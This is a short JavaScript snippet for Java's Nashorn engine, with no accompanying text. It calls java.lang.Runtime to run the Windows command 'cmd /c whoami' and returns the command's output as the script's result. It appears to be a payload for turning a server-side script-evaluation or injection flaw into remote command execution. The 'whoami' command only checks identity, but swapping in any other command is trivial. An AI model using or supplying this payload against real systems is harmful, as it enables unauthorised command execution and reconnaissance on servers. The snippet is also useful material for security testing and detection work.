var rt = Java.type("java.lang.Runtime").getRuntime();
var p = rt.exec("cmd /c whoami");
var br = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream(),"GBK"));
var s = "";
var l;
while ((l = br.readLine()) != null) { s += l + "\n"; }
s;
